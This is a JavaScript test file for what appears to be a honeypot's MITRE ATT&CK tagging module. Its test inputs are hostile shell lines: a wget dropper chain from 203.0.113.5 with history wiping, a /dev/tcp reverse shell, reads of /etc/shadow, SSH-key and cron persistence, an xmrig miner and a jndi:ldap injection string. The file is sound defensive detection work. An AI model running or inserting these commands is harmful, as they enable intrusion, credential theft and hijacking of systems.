// Run with: cd frontend && node --test src/__tests__/*.test.js
import { test } from "node:test";
import assert from "node:assert/strict";
import { commandTechniques, tagEvent, summarizeTechniques, technique } from "../lib/mitre.js";

const ids = (list) => list.map((t) => (typeof t === "string" ? t : t.id)).sort();

test("discovery commands", () => {
  assert.deepEqual(ids(commandTechniques("whoami")), ["T1033", "T1059.004"]);
  assert.ok(commandTechniques("uname -a; cat /proc/cpuinfo | grep name").includes("T1082"));
  assert.ok(commandTechniques("cat /etc/passwd").includes("T1087.001"));
  assert.ok(commandTechniques("cat /etc/shadow").includes("T1003.008"));
  assert.ok(commandTechniques("/sbin/ifconfig -a").includes("T1016"));
});

test("typical bot dropper chain", () => {
  const got = commandTechniques("cd /tmp && wget http://203.0.113.5/x.sh; chmod +x x.sh; ./x.sh; rm -rf x.sh; history -c");
  for (const want of ["T1083", "T1105", "T1222.002", "T1070.004", "T1070.003"]) {
    assert.ok(got.includes(want), `missing ${want} in ${got}`);
  }
});

test("persistence and miners", () => {
  assert.ok(commandTechniques('echo "ssh-rsa AAAA" >> ~/.ssh/authorized_keys').includes("T1098.004"));
  assert.ok(commandTechniques("(crontab -l; echo '* * * * * /tmp/x') | crontab -").includes("T1053.003"));
  assert.ok(commandTechniques("./xmrig -o stratum+tcp://pool:3333").includes("T1496"));
  assert.ok(commandTechniques("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1").includes("T1095"));
});

test("windows profile uses the Windows shell technique", () => {
  assert.ok(commandTechniques("whoami", { windows: true }).includes("T1059.003"));
  assert.ok(!commandTechniques("whoami", { windows: true }).includes("T1059.004"));
});

test("no false hits on plain words", () => {
  // "identify" must not count as "id"; "lsblk" is not "ls".
  assert.deepEqual(ids(commandTechniques("echo identify")), ["T1059.004"]);
  assert.ok(!commandTechniques("lsblk").includes("T1083"));
  assert.deepEqual(commandTechniques(""), []);
});

test("event tags", () => {
  assert.deepEqual(ids(tagEvent({ event_type: "login_attempt" })), ["T1110"]);
  assert.deepEqual(ids(tagEvent({ event_type: "smb_read_file" })), ["T1039"]);
  assert.ok(ids(tagEvent({ event_type: "ssh_command", command: "id", profile: "linux_server" })).includes("T1033"));
  assert.deepEqual(ids(tagEvent({ event_type: "captured_payload", service: "http_linux" })), ["T1190"]);
  assert.deepEqual(ids(tagEvent({ event_type: "request", path: "/?x=${jndi:ldap://a/b}" })), ["T1190"]);
  assert.deepEqual(tagEvent({ event_type: "session_end" }), []);
  assert.deepEqual(tagEvent(null), []);
});

test("summary is in kill-chain order", () => {
  const sum = summarizeTechniques([
    { event_type: "ssh_command", command: "wget http://x/y", timestamp: "t3" },
    { event_type: "login_attempt", timestamp: "t1" },
    { event_type: "login_attempt", timestamp: "t1b" },
    { event_type: "login_success", timestamp: "t2" },
  ]);
  const tactics = sum.map((s) => s.tactic);
  assert.equal(tactics[0], "Initial Access");
  assert.ok(tactics.indexOf("Credential Access") < tactics.indexOf("Command and Control"));
  const brute = sum.find((s) => s.id === "T1110");
  assert.equal(brute.count, 2);
  assert.equal(brute.firstSeen, "t1");
});

test("technique lookup", () => {
  assert.equal(technique("T1110").tactic, "Credential Access");
  assert.equal(technique("T9999"), null);
});

test("breadcrumb events map to credential theft and lateral movement", () => {
  assert.deepEqual(tagEvent({ event_type: "breadcrumb_read" }).map((t) => t.id), ["T1552.001"]);
  assert.deepEqual(tagEvent({ event_type: "breadcrumb_used" }).map((t) => t.id).sort(), ["T1021", "T1078"]);
});
